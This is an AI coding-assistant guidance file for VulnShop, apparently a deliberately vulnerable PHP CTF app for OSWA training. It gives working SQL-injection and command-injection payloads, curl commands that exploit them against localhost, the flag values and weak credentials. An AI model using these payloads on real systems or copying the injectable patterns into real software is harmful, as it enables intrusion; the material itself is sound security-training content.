# CLAUDE.md

This file provides guidance to Claude Code (claude.ai/code) when working with code in this repository.

## Project Overview

VulnShop is a deliberately vulnerable web application designed as a Capture The Flag (CTF) challenge for OffSec OSWA exam preparation. It contains intentional security vulnerabilities and should NEVER be deployed on public networks or production environments.

**CTF Structure:**
- **Flag 1 (local.txt):** Requires exploiting SQL injection to gain admin access
- **Flag 2 (proof.txt):** Requires command injection RCE + sudo privilege escalation

The challenge simulates real-world penetration testing scenarios commonly found in OSWA exams.

**CRITICAL**: This is a vulnerable training application. When working with this codebase:
- DO NOT improve security or fix vulnerabilities unless explicitly instructed to demonstrate remediation
- DO provide analysis of vulnerabilities and their impacts
- DO help with documentation, testing methodology, and educational content
- DO NOT suggest "best practices" or security hardening unprompted

## Architecture

**Technology Stack:**
- Frontend: PHP 8.2 with inline HTML/CSS
- Backend: PHP with direct MySQL queries (no framework)
- Database: MySQL 8.0
- Web Server: Apache (via php:8.2-apache Docker image)
- Containerization: Docker Compose

**Application Structure:**
```
app/
├── index.php      # Landing page with CTF objectives
├── login.php      # Authentication (SQL injection vulnerability) → Path to Flag 1
├── admin.php      # Admin panel (displays local.txt flag)
├── system.php     # System diagnostics (command injection) → Path to Flag 2
├── search.php     # Product search (SQL injection, reflected XSS)
├── profile.php    # User profiles (IDOR, stored XSS, SQL injection)
├── upload.php     # File upload (unrestricted upload vulnerability)
├── config.php.bak # Exposed backup file (information disclosure)
├── local.txt      # Flag 1 (644 permissions, readable by www-data)
└── proof.txt      # Flag 2 (600 permissions, root-owned, requires sudo)
```

## CTF Challenge Flow

### Path to Flag 1: local.txt
1. **Exploit SQL injection in login.php**
   - Payload: `admin' OR '1'='1' --` in username field
   - Bypasses authentication and logs in as admin user
2. **Access admin.php**
   - Displays the local.txt flag upon successful admin authentication
   - Flag: `a8f3c9e2b1d7f6a4e5c8b9d2f1a3e7c6`

### Path to Flag 2: proof.txt
1. **Gain admin access** (complete Flag 1 first)
2. **Navigate to system.php** (System Diagnostics page)
3. **Exploit command injection vulnerability**
   - Ping parameter is passed directly to shell_exec()
   - Payload: `127.0.0.1; sudo cat /var/www/html/proof.txt`
4. **Use sudo privilege escalation**
   - www-data user has NOPASSWD sudo access to cat proof.txt
   - This simulates a common misconfiguration
   - Flag: `9f2e8d1c7b4a6f3e9d8c7b6a5f4e3d2c`

## Development Commands

**Start the application:**
```bash
docker-compose up -d --build
```

**Stop the application:**
```bash
docker-compose down
```

**View logs:**
```bash
docker-compose logs web
docker-compose logs db
```

**Access application:**
- URL: http://localhost:8080
- Ports: Web (8080), MySQL (3306, internal only)

**Rebuild after code changes:**
```bash
docker-compose up -d --build
```

**Database access:**
```bash
docker-compose exec db mysql -u webapp -pweak_password123 vulnerable_db
```

**Shell access to web container:**
```bash
docker-compose exec web bash
```

## Intentional Vulnerabilities

This application demonstrates OSWA exam-relevant vulnerabilities:

1. **SQL Injection** - login.php, search.php, profile.php
   - No input sanitization or prepared statements
   - Direct string concatenation in queries

2. **Command Injection** - system.php
   - User input passed directly to shell_exec()
   - No input validation or sanitization

3. **Broken Access Control** - admin.php
   - Only checks session variable (bypassable via SQL injection)

4. **Sudo Misconfiguration** - docker-entrypoint.sh
   - www-data has NOPASSWD sudo access to cat proof.txt
   - Simulates real-world privilege escalation scenario

5. **Cross-Site Scripting (XSS)**
   - Reflected XSS in search.php
   - Stored XSS in profile.php bio field

6. **Insecure Direct Object Reference (IDOR)** - profile.php
   - No authorization checks on user ID parameter

7. **Unrestricted File Upload** - upload.php
   - No file type validation
   - Files stored in web-accessible directory

8. **Information Disclosure** - config.php.bak
   - Exposed backup file with credentials

## Default Test Credentials

| Username | Password | Role  |
|----------|----------|-------|
| admin    | admin123 | admin |
| john     | password | user  |
| alice    | 123456   | user  |
| bob      | qwerty   | user  |

## Testing the CTF Challenge

**Flag 1 (SQL Injection):**
```bash
curl -X POST http://localhost:8080/login.php \
  -d "username=admin' OR '1'='1'--&password=anything" \
  -c cookies.txt

curl http://localhost:8080/admin.php -b cookies.txt
```

**Flag 2 (Command Injection + Sudo):**
```bash
# After logging in as admin, access system.php
curl "http://localhost:8080/system.php?ping=127.0.0.1; sudo cat /var/www/html/proof.txt" \
  -b cookies.txt
```

## Important Implementation Details

- **Flag Permissions:** Set by docker-entrypoint.sh on container startup
  - local.txt: 644, owned by www-data (accessible via file_get_contents)
  - proof.txt: 600, owned by root (requires sudo)

- **Sudo Configuration:** Added in docker-entrypoint.sh
  - Allows www-data to run `sudo cat /var/www/html/proof.txt` without password

- **No Security Measures:**
  - No prepared statements
  - No output encoding (except in specific places)
  - No input validation
  - No CSRF tokens
  - No security headers
  - Error reporting enabled

## Working with This Codebase

When asked to analyze or work with VulnShop:
1. Understand the CTF challenge flow before suggesting changes
2. If adding new vulnerabilities, maintain consistency with OSWA exam topics
3. If demonstrating remediation, clearly document what was changed and why
4. Reference README.md and HINTS.md for challenge walkthrough
5. Test changes by rebuilding: `docker-compose up -d --build`
6. Never fix vulnerabilities unless explicitly asked to demonstrate secure coding
